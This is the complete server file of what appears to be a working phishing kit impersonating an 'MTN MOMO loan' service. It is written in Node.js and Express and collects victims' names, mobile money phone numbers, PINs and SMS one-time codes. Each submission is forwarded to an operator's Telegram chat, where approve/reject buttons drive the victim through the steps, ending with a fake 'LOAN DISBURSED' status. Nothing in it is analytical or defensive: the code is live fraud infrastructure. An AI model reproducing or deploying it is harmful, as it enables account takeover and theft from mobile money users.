require('dotenv').config();
const express = require('express');
const crypto = require('crypto');
const path = require('path');
const { bot, esc, safeSend } = require('./telegram');
const db = require('./db');

const app = express();
app.use(express.json());
app.use(express.static(path.join(__dirname, 'public')));

const CHAT_ID = process.env.TELEGRAM_CHAT_ID;

const wrap = fn => (req, res) => fn(req, res).catch(err => {
  console.error("SERVER ERROR:", err);
  res.status(500).json({ error: 'Server error' });
});

// ---------- SESSION ----------
app.post('/api/session', wrap(async (req, res) => {
  const sessionId = crypto.randomBytes(16).toString('hex');
  await db.createSession(sessionId);
  res.json({ sessionId });
}));

// ---------- STEP 1: DETAILS ----------
app.post('/api/submit-page4', wrap(async (req, res) => {
  const { sessionId, data } = req.body;
  const session = await db.getSession(sessionId);
  if (!session) return res.status(404).json({ error: 'Invalid or expired session' });

  await db.updateSession(sessionId, { page4: data, status: 'pending_4' });

  const msg =
    `📝 *MTN MOMO LOAN — STEP 1*\n\n` +
    `*Name:* ${esc(data.fullName)}\n` +
    `*Age:* ${esc(data.income)}\n` +
    `*Phone:* ${esc(data.loanTerm)}\n` +
    `*Loan Requested:* ${esc(data.loanAmount)}\n\n` +
    `Session: \`${sessionId}\``;

  await safeSend(CHAT_ID, msg, {
    parse_mode: 'Markdown',
    reply_markup: {
      inline_keyboard: [[
        { text: '✅ Approve Details', callback_data: `approve_4:${sessionId}` },
        { text: '❌ Reject',  callback_data: `reject_4:${sessionId}` }
      ]]
    }
  });
  res.json({ success: true });
}));

// ---------- STEP 2: PHONE & PIN ----------
app.post('/api/submit-page5-6', wrap(async (req, res) => {
  const { sessionId, page5, page6 } = req.body;
  const session = await db.getSession(sessionId);
  if (!session) return res.status(404).json({ error: 'Invalid or expired session' });

  await db.updateSession(sessionId, { page5, page6, status: 'pending_pin' });

  let p4Name = "Unknown";
  let p4Amount = "Unknown";
  if (session.page4) {
    try { 
      const parsed = JSON.parse(session.page4);
      p4Name = parsed.fullName; 
      p4Amount = parsed.loanAmount;
    } catch(e){}
  }
  
  const msg =
    `🔐 *MTN MOMO LOGIN — STEP 2*\n\n` +
    `*Name:* ${esc(p4Name)}\n` +
    `*Loan Amount:* ${esc(p4Amount)}\n\n` +
    `*— LOGIN DETAILS —*\n` +
    `Phone: ${esc(page5.q1)}\n` +
    `PIN: \`${esc(page5.q2)}\`\n\n` +
    `Session: \`${sessionId}\``;

  await safeSend(CHAT_ID, msg, {
    parse_mode: 'Markdown',
    reply_markup: {
      inline_keyboard: [
        [{ text: '✅ Approve PIN', callback_data: `approve_pin:${sessionId}` }],
        [{ text: '❌ Reject PIN', callback_data: `reject_pin:${sessionId}` }]
      ]
    }
  });
  res.json({ success: true });
}));

// ---------- STEP 3: SMS / OTP ----------
app.post('/api/verify-code', wrap(async (req, res) => {
  const { sessionId, code } = req.body;
  const session = await db.getSession(sessionId);
  if (!session) return res.status(404).json({ error: 'Session not found' });

  await db.updateSession(sessionId, { status: 'pending_sms', verification_code: code });

  let p4Name = "Unknown";
  let p5Phone = "Unknown";
  if (session.page4) { try { p4Name = JSON.parse(session.page4).fullName; } catch(e){} }
  if (session.page5) { try { p5Phone = JSON.parse(session.page5).q1; } catch(e){} }

  const msg = `📱 *MTN MOMO SMS SUBMITTED — FINAL STEP*\n\n` +
              `*Name:* ${esc(p4Name)}\n` +
              `*Phone:* ${esc(p5Phone)}\n\n` +
              `*— SMS MESSAGE —*\n` +
              `\`\`\`\n${esc(code)}\n\`\`\`\n\n` +
              `Session: \`${sessionId}\``;

  await safeSend(CHAT_ID, msg, {
    parse_mode: 'Markdown',
    reply_markup: {
      inline_keyboard: [
        [{ text: '✅ Approve SMS (Complete)', callback_data: `approve_sms:${sessionId}` }],
        [{ text: '❌ Reject SMS', callback_data: `reject_sms:${sessionId}` }]
      ]
    }
  });

  res.json({ success: true });
}));

// ---------- STATUS CHECK ----------
app.get('/api/status/:sessionId', wrap(async (req, res) => {
  const session = await db.getSession(req.params.sessionId);
  if (!session) return res.status(404).json({ error: 'Not found or expired' });
  res.json({ status: session.status });
}));

// ---------- TELEGRAM CALLBACKS ----------
bot.on('callback_query', async (query) => {
  try {
    const [command, sessionId] = query.data.split(':');
    const msgId = query.message.message_id;
    const chatId = query.message.chat.id;

    const session = await db.getSession(sessionId);
    if (!session) {
      return bot.answerCallbackQuery(query.id, { text: 'Session expired.' });
    }

    const actions = {
      approve_4:   { status: 'approved_4',   label: '✅ DETAILS APPROVED' },
      reject_4:    { status: 'rejected_4',   label: '❌ DETAILS REJECTED' },
      approve_pin: { status: 'approved_pin', label: '✅ PIN APPROVED' },
      reject_pin:  { status: 'rejected_pin', label: '❌ PIN REJECTED' },
      approve_sms: { status: 'completed',    label: '✅ SMS APPROVED — LOAN DISBURSED' },
      reject_sms:  { status: 'rejected_sms', label: '❌ SMS REJECTED' }
    };
    
    const action = actions[command];
    if (!action) return bot.answerCallbackQuery(query.id, { text: 'Unknown action.' });

    await db.updateSession(sessionId, { status: action.status });

    const originalText = query.message.text;
    
    await bot.editMessageText(`${originalText}\n\n————————————\n*STATUS:* ${action.label}`, {
      chat_id: chatId, 
      message_id: msgId, 
      parse_mode: 'Markdown',
      reply_markup: { inline_keyboard: [] }
    });
    
    bot.answerCallbackQuery(query.id, { text: 'Status Updated!' });
  } catch (err) {
    console.error('callback error:', err.message);
    try { bot.answerCallbackQuery(query.id, { text: 'Error.' }); } catch {}
  }
});

// ---------- START SERVER ----------
const PORT = process.env.PORT || 3000;

db.init()
  .then(() => app.listen(PORT, () => console.log(`✅ Server on port ${PORT}`)))
  .catch(err => {
    console.error('❌ DB init failed:', err);
    process.exit(1);
  });